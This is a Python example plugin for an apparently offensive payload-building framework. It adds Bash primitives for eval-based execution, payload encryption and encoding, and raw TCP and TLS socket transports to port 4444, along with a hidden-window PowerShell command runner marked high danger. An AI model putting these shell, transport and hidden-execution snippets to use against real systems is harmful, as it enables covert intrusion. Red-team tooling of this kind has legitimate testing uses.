"""Example heaphasteus plugin.

This file is loaded automatically from ``plugins/``.  It demonstrates:

* adding a language pack (Bash/POSIX shell primitives)
* adding a payload with an inline template
* adding an interactive/TUI command
"""

from __future__ import annotations

from modules.capabilities import LanguagePack, Primitive

BASH_PACK = LanguagePack(
    language="bash",
    name="Bash / POSIX shell",
    version="4+",
    renderer="generic",
    notes="Uses common shell tools; availability varies by target.",
    primitives=(
        Primitive(
            key="bash-c",
            name="bash -c",
            category="execution",
            description="Run a command string in a child shell.",
            requires=("bash",),
            snippet='bash -c "id"',
        ),
        Primitive(
            key="eval",
            name="eval",
            category="execution",
            description="Evaluate a string in the current shell.",
            requires=("bash",),
            snippet='eval "$PAYLOAD"',
        ),
        Primitive(
            key="openssl-enc",
            name="openssl enc",
            category="encryption",
            description="AES-256-CBC with PBKDF2 via the openssl CLI.",
            requires=("openssl",),
            security="strong",
            snippet=(
                "openssl enc -aes-256-cbc -pbkdf2 -salt "
                "-in payload -out payload.enc"
            ),
        ),
        Primitive(
            key="gpg",
            name="gpg",
            category="encryption",
            description="OpenPGP encryption.",
            requires=("gpg",),
            security="strong",
            snippet="gpg --encrypt --recipient user payload",
        ),
        Primitive(
            key="dev-tcp",
            name="/dev/tcp",
            category="transport",
            description="Bash TCP redirection.",
            requires=("bash",),
            snippet="exec 3<>/dev/tcp/127.0.0.1/4444",
        ),
        Primitive(
            key="s-client",
            name="openssl s_client",
            category="transport",
            description="TLS client stream.",
            requires=("openssl",),
            security="strong",
            snippet="openssl s_client -quiet -connect 127.0.0.1:4444",
        ),
        Primitive(
            key="tar",
            name="tar",
            category="packaging",
            description="Tar archive.",
            requires=("tar",),
            snippet="tar -czf payload.tar.gz payload",
        ),
        Primitive(
            key="gzip",
            name="gzip",
            category="packaging",
            description="Gzip stream.",
            requires=("gzip",),
            snippet="gzip -c payload > payload.gz",
        ),
        Primitive(
            key="base64",
            name="base64",
            category="packaging",
            description="Base64 text encoding.",
            requires=("base64",),
            snippet="base64 -w0 payload > payload.b64",
        ),
    ),
)

POWERSHELL_EXEC = {
    "slug": "exec/powershell",
    "name": "PowerShell Command Runner",
    "category": "exec",
    "description": "Runs a single command from a hidden PowerShell process.",
    "inline_template": 'powershell -NoP -NonI -W Hidden -Command "{{CMD}}"',
    "language": "powershell",
    "extension": "ps1",
    "platforms": ["windows"],
    "danger": "high",
    "transport": "local",
    "requires": ["powershell"],
    "notes": "Plugin-provided payload using an inline template.",
    "options": [
        {
            "name": "CMD",
            "description": "Command to execute",
            "default": "whoami",
            "kind": "text",
        }
    ],
}


def _demo(session, args):
    session.say("[green]plugin demo[/green]")
    app = getattr(session, "app", None)
    if app is not None:
        session.say(f"payloads in registry: {len(app.registry.specs)}")
    else:
        session.say(f"active language: {session.recipe.language}")


def register(api) -> None:
    api.add_language_pack(BASH_PACK)
    api.add_payload(POWERSHELL_EXEC)
    api.add_command("demo", _demo, "show the example plugin status")
